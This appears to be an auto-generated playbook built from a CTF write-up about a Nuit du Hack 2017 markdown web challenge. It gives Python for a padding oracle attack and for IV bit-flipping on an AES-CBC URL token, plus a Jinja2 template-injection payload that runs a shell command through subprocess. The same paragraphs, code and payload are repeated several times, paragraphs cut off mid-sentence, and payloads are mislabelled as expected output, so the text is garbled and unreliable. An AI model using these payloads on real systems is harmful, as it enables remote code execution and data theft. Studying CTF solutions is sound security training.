# Mark is falling down drunk (crypto/web)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-99284E99266D5FCD`
> Repository: p4-team/ctf
> Original path: 2017-04-01-nuit-du-hack-quals/markdown/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2017-04-01-nuit-du-hack-quals/markdown/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `aes`
**Platform:** 2017 04 01 Nuit Du Hack Quals
**Difficulty:** 

## Description

PL In the task we get a link for a webpage where someone deployed an application for parsing markdown. There are a couple of example links. We notice that the URL is always the same, but the contains a long hex-string, which probably points to the actual page displayed. If we modify the hex-string the page crashes or gives us incorrect url message. This seems like a standard setup for padding oracle attack. We assume that the hex-string is actually AES CBC encrypted data. The first 16 bytes seems to indicate this even more because they are always deadbeefcafedeadbeefcafe04030201 which seems like a nice IV. So we run our padding oracle attack. For more in depth description of the attack refer

## Concept

PL In the task we get a link for a webpage where someone deployed an application for parsing markdown. There are a couple of example links. We notice that the URL is always the same, but the contains a long hex-string, which probably points to the actual page displayed. If we modify the hex-string the page crashes or gives us incorrect url message. This seems like a standard setup for padding oracle attack. We assume that the hex-string is actually AES CBC encrypted data. The first 16 bytes seems to indicate this even more because they are always deadbeefcafedeadbeefcafe04030201 which seems like a nice IV. So we run our padding oracle attack. For more in depth description of the attack refer

## Objective

Reproduce the documented solution for Mark is falling down drunk (crypto/web) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- ENG
- ENG (command 2)
- PL version
- PL version (command 2)

## Tools

python, pycryptodome

## Phases

### analysis: ENG

PL In the task we get a link for a webpage where someone deployed an application for parsing markdown. There are a couple of example links. We notice that the URL is always the same, but the contains a long hex-string, which probably points to the actual page displayed. If we modify the hex-string the page crashes or gives us incorrect url message. This seems like a standard setup for padding oracle attack. We assume that the hex-string is actually AES CBC encrypted data. The first 16 bytes seem

```python
import requests
from crypto_commons.symmetrical.symmetrical import oracle_padding_recovery

data = 'deadbeefcafedeadbeefcafe0403020131fdd089e91025df9510efa46b2085aac738ae5e03daa6495e2e4ee83283282a5be01dd6d817df2c0e69cd613c7da160a6aab9f02d175ac549feb6b674fa6f65'

print(oracle_padding_recovery(data, oracle))

# https://gitlab.com/gitlab-org/gitlab-ce/raw/master/README.md
```

**Expected:** {{ config['page'] }}
...
{% set loadedClasses = ''.__class__.__mro__[1].__subclasses__() %} 
{% for loadedClass in loadedClasses %} 
	{% if loadedClass.__name__ == 'catch_warnings' %} 
		{% set builtinsReference = loadedClass()._module.__builtins__ %} 
		{% set os = builtinsReference['__import__']('subprocess') %}
		{{ os.check_output('cat app/flag', shell=True) }}
	{% endif %} 
{% endfor %}

**Fallback:** if we accidentally set the last byte to \01 then the decryption will not fail, since this is a proper padding.

### analysis: ENG (command 2)

PL In the task we get a link for a webpage where someone deployed an application for parsing markdown. There are a couple of example links. We notice that the URL is always the same, but the contains a long hex-string, which probably points to the actual page displayed. If we modify the hex-string the page crashes or gives us incorrect url message. This seems like a standard setup for padding oracle attack. We assume that the hex-string is actually AES CBC encrypted data. The first 16 bytes seem

```python
data = 'deadbeefcafedeadbeefcafe0403020152208110d1a06ce628ff8e10f4cbc1aa96ac276f57b6d80e50df1050c455fdf440d56ae51399ceb30b5b69153ddc230219e3f662023665e8885c90867b8c3a02'.decode("hex")
old_iv = list(data[:16])
target_payload = list(pad("https://p4.team?"))
pt = "https://raw.githubusercontent.com/dlitz/pycrypto/master/README\02\02"[:16]
new_iv = "".join([chr(ord(old_iv[i]) ^ ord(pt[i]) ^ ord(target_payload[i])) for i in range(16)])
payload = (new_iv + data[16:]).encode("hex")
print(payload)
```

**Expected:** {{ config['page'] }}
...
{% set loadedClasses = ''.__class__.__mro__[1].__subclasses__() %} 
{% for loadedClass in loadedClasses %} 
	{% if loadedClass.__name__ == 'catch_warnings' %} 
		{% set builtinsReference = loadedClass()._module.__builtins__ %} 
		{% set os = builtinsReference['__import__']('subprocess') %}
		{{ os.check_output('cat app/flag', shell=True) }}
	{% endif %} 
{% endfor %}

**Fallback:** if we accidentally set the last byte to \01 then the decryption will not fail, since this is a proper padding.

### analysis: PL version

W zadaniu dostajemy link do strony gdzie ktoś udostępnił swoją aplikacje do parsowania markdown. Jest tam kilka przykładowych linków. Zauważamy, że URL jest zawsze taki sam, ale zawiera długi hex-string, który najpewniej opisuje własciwą stronę. Jeśli zmienimy ten hex-string to strona się wysypuje lub dostajemy incorrect url. To wygląda jak standardowy setup dla ataku padding oracle. Zakładamy tu, że hex-string to w rzeczywistości szyfrogram AES CBC. Pierwsze 16 bajtów mocno to sugeruje bo to za

```python
import requests
from crypto_commons.symmetrical.symmetrical import oracle_padding_recovery

data = 'deadbeefcafedeadbeefcafe0403020131fdd089e91025df9510efa46b2085aac738ae5e03daa6495e2e4ee83283282a5be01dd6d817df2c0e69cd613c7da160a6aab9f02d175ac549feb6b674fa6f65'

print(oracle_padding_recovery(data, oracle))

# https://gitlab.com/gitlab-org/gitlab-ce/raw/master/README.md
```

**Expected:** {{ config['page'] }}
...
{% set loadedClasses = ''.__class__.__mro__[1].__subclasses__() %} 
{% for loadedClass in loadedClasses %} 
	{% if loadedClass.__name__ == 'catch_warnings' %} 
		{% set builtinsReference = loadedClass()._module.__builtins__ %} 
		{% set os = builtinsReference['__import__']('subprocess') %}
		{{ os.check_output('cat app/flag', shell=True) }}
	{% endif %} 
{% endfor %}

### analysis: PL version (command 2)

W zadaniu dostajemy link do strony gdzie ktoś udostępnił swoją aplikacje do parsowania markdown. Jest tam kilka przykładowych linków. Zauważamy, że URL jest zawsze taki sam, ale zawiera długi hex-string, który najpewniej opisuje własciwą stronę. Jeśli zmienimy ten hex-string to strona się wysypuje lub dostajemy incorrect url. To wygląda jak standardowy setup dla ataku padding oracle. Zakładamy tu, że hex-string to w rzeczywistości szyfrogram AES CBC. Pierwsze 16 bajtów mocno to sugeruje bo to za

```python
data = 'deadbeefcafedeadbeefcafe0403020152208110d1a06ce628ff8e10f4cbc1aa96ac276f57b6d80e50df1050c455fdf440d56ae51399ceb30b5b69153ddc230219e3f662023665e8885c90867b8c3a02'.decode("hex")
old_iv = list(data[:16])
target_payload = list(pad("https://p4.team?"))
pt = "https://raw.githubusercontent.com/dlitz/pycrypto/master/README\02\02"[:16]
new_iv = "".join([chr(ord(old_iv[i]) ^ ord(pt[i]) ^ ord(target_payload[i])) for i in range(16)])
payload = (new_iv + data[16:]).encode("hex")
print(payload)
```

**Expected:** {{ config['page'] }}
...
{% set loadedClasses = ''.__class__.__mro__[1].__subclasses__() %} 
{% for loadedClass in loadedClasses %} 
	{% if loadedClass.__name__ == 'catch_warnings' %} 
		{% set builtinsReference = loadedClass()._module.__builtins__ %} 
		{% set os = builtinsReference['__import__']('subprocess') %}
		{{ os.check_output('cat app/flag', shell=True) }}
	{% endif %} 
{% endfor %}

## Source

- Repository: `p4-team/ctf`
- Path: `2017-04-01-nuit-du-hack-quals/markdown/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2017-04-01-nuit-du-hack-quals/markdown/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
